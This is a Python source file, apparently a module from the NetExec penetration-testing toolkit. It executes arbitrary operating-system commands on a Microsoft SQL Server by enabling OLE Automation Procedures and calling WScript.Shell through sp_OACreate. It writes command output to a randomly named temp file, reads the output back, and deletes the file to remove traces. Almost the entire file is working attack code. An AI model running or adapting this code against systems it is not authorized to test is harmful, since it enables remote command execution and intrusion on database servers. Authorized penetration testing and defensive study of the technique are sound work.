from nxc.helpers.misc import gen_random_string


class OLEEXEC:
    def __init__(self, mssql):
        self.mssql = mssql
        self.mssql_conn = mssql.conn
        self.logger = mssql.logger
        self.output_path = None

    def run_query(self, query, error):
        self.logger.debug(f"Attempting to execute query: {query}")
        rows = self.mssql_conn.sql_query(query)
        if self.mssql_conn.lastError:
            self.logger.fail(f"{error}: {self.mssql_conn.lastError}")
        return rows

    def resolve_output_path(self):
        # GetSpecialFolder(2) is the SQL service account's own temp, where it can both write and delete
        raw = self.run_query("""
        DECLARE @fso INT, @folder INT, @path VARCHAR(8000);
        EXEC sp_OACreate 'Scripting.FileSystemObject', @fso OUT;
        EXEC sp_OAMethod @fso, 'GetSpecialFolder', @folder OUT, 2;
        EXEC sp_OAGetProperty @folder, 'Path', @path OUT;
        EXEC sp_OADestroy @folder;
        EXEC sp_OADestroy @fso;
        SELECT @path;
        """, "Error resolving temporary directory")

        temp_dir = "C:\\Windows\\Temp"
        if raw and raw[0]:
            val = next(iter(raw[0].values()))
            resolved = (val.decode("cp850") if isinstance(val, bytes) else str(val)).strip()
            if resolved:
                temp_dir = resolved
        return f"{temp_dir}\\{gen_random_string(8)}.log"

    def execute(self, command, get_output):
        output = ""

        self.mssql.backup_and_enable("advanced options")
        self.mssql.backup_and_enable("Ole Automation Procedures")

        try:
            self.output_path = self.resolve_output_path()
            self.logger.debug(f"Command output path: {self.output_path}")
            escaped_command = command.replace("'", "''")
            escaped_output = self.output_path.replace("'", "''")

            self.run_query(f"""
            DECLARE @shell INT;
            EXEC sp_oacreate 'WScript.Shell', @shell OUT;
            EXEC sp_oamethod @shell, 'Run', NULL, 'cmd.exe /c "{escaped_command}" > {escaped_output}', 0, 1;
            EXEC sp_oadestroy @shell;
            """, "Error running command via OLE automation")

            if get_output:
                output = self.read_output(escaped_output)
        finally:
            self.cleanup()
            self.mssql.restore("Ole Automation Procedures")
            self.mssql.restore("advanced options")

        return output

    def read_output(self, escaped_output):
        raw = self.run_query(f"""
        DECLARE @fso INT, @file INT, @rc INT, @line VARCHAR(8000), @result VARCHAR(MAX), @eof INT;
        SET @result = '';

        EXEC sp_OACreate 'Scripting.FileSystemObject', @fso OUT;
        EXEC @rc = sp_OAMethod @fso, 'OpenTextFile', @file OUT, '{escaped_output}', 1;

        IF @rc = 0
        BEGIN
            WHILE 1 = 1
            BEGIN
                SET @eof = NULL;
                EXEC sp_OAGetProperty @file, 'AtEndOfStream', @eof OUT;
                IF @eof IS NULL OR @eof = 1 BREAK;
                EXEC sp_OAMethod @file, 'ReadLine', @line OUT;
                SET @result = @result + ISNULL(@line, '') + CHAR(10);
            END;
            EXEC sp_OAMethod @file, 'Close', NULL;
            EXEC sp_OADestroy @file;
        END;

        EXEC sp_OADestroy @fso;
        SELECT @result;
        """, "Error reading command output")

        self.logger.debug(f"Raw results from query: {raw}")
        if raw and raw[0]:
            val = next(iter(raw[0].values()))
            if isinstance(val, bytes):
                return val.decode("cp850").strip()
            if val is not None:
                return str(val).strip()
        return ""

    def cleanup(self):
        if not self.output_path:
            return
        escaped_output = self.output_path.replace("'", "''")
        delete_query = f"""
        DECLARE @fso INT;
        EXEC sp_OACreate 'Scripting.FileSystemObject', @fso OUT;
        EXEC sp_OAMethod @fso, 'DeleteFile', NULL, '{escaped_output}';
        EXEC sp_OADestroy @fso;
        """
        self.logger.debug(f"Attempting to execute query: {delete_query}")
        self.mssql_conn.sql_query(delete_query)
        if self.mssql_conn.lastError:
            self.logger.fail(f"Error deleting '{self.output_path}', artifact may remain: {self.mssql_conn.lastError}")
